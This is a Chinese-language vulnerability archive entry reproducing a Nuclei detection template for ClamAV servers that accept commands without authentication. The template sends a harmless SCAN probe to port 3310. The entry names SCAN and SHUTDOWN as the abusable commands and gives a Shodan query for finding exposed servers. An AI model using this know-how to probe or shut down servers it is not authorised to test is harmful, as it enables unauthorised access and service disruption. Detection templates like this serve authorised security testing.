---
title: 'clamav-unauth: ClamAV Server - Unauthenticated Access'
cve: ''
severity: 高危
type: ''
vendor: ''
product: clamav
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/network/misconfig/clamav-unauth.yaml
biupoc_url: https://poc.biu.life/ti/rGbc8ePRC1rhficV5xxZsxJ0OTsEqpWCWQFQ13eHtvhF8_HjztwUpH9i4MNXDxiuU4fqDXrzC_E4NrtWK1NwUoO3_RiLbMrC
references:
- https://s4e.io/tools/clamav-server-unauthenticated-access-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/network/clamav-unauth.yaml
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.2.6
---

# clamav-unauth: ClamAV Server - Unauthenticated Access

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rGbc8ePRC1rhficV5xxZsxJ0OTsEqpWCWQFQ13eHtvhF8_HjztwUpH9i4MNXDxiuU4fqDXrzC_E4NrtWK1NwUoO3_RiLbMrC) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：clamav
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ClamAV server 0.99.2, and possibly other previous versions, allow the executionof dangerous service commands without authentication. Specifically, the command 'SCAN'may be used to list system files and the command 'SHUTDOWN' shut downs the service.

## PoC

```yaml
id: clamav-unauth

info:
  name: ClamAV Server - Unauthenticated Access
  author: dwisiswant0
  severity: high
  description: |
    ClamAV server 0.99.2, and possibly other previous versions, allow the execution
    of dangerous service commands without authentication. Specifically, the command 'SCAN'
    may be used to list system files and the command 'SHUTDOWN' shut downs the service.
  reference:
    - https://seclists.org/nmap-dev/2016/q2/201
    - https://bugzilla.clamav.net/show_bug.cgi?id=11585
  metadata:
    verified: true
    max-request: 1
    shodan-query: port:3310 product:"ClamAV" version:"0.99.2"
  tags: network,clamav,unauth,seclists,misconfig,tcp,vuln
tcp:
  - inputs:
      - data: "SCAN /nonexistent/{{to_lower(rand_text_alpha(10))}}\r\n"
    host:
      - "{{Hostname}}"
    port: 3310
    read-size: 48

    matchers:
      - type: word
        words:
          - "No such"
          - "lstat() failed"
        condition: and
# digest: 490a00463044022047b0a75d4aa90ea5502e36781f5bbf89169538d3f1ad7141dbdab74f0088ef99022040e44e6861557559d0eb2e10bdfd102b0df28426cfa9042bc6049c11b3b2e9aa:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_clamav-unauth-clamav-server-unauthenticated-access.yaml`](../../pocs/2025/2025_clamav-unauth-clamav-server-unauthenticated-access.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/network/misconfig/clamav-unauth.yaml
- https://s4e.io/tools/clamav-server-unauthenticated-access-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/network/clamav-unauth.yaml
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.2.6
